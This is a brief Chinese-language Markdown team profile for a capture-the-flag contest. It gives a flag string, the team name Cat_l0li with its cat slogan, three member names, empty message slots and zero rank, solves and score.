xswctf{c5df30edaa87}
```



# 团队

## 名称

**Cat_l0li**



## 口号

**猫猫或许是世间真理**



## 成员

### 队长

- **Evira**

### 队员

- **daaa**
- **probie**



## 留言

### Evira

- **暂无**

### daaa

- **暂无**

### probie

- **暂无**



# 成果

## 排名

- **0 / ?**

## 解题

- **0 / ?**

## 分数

- **0 / ?**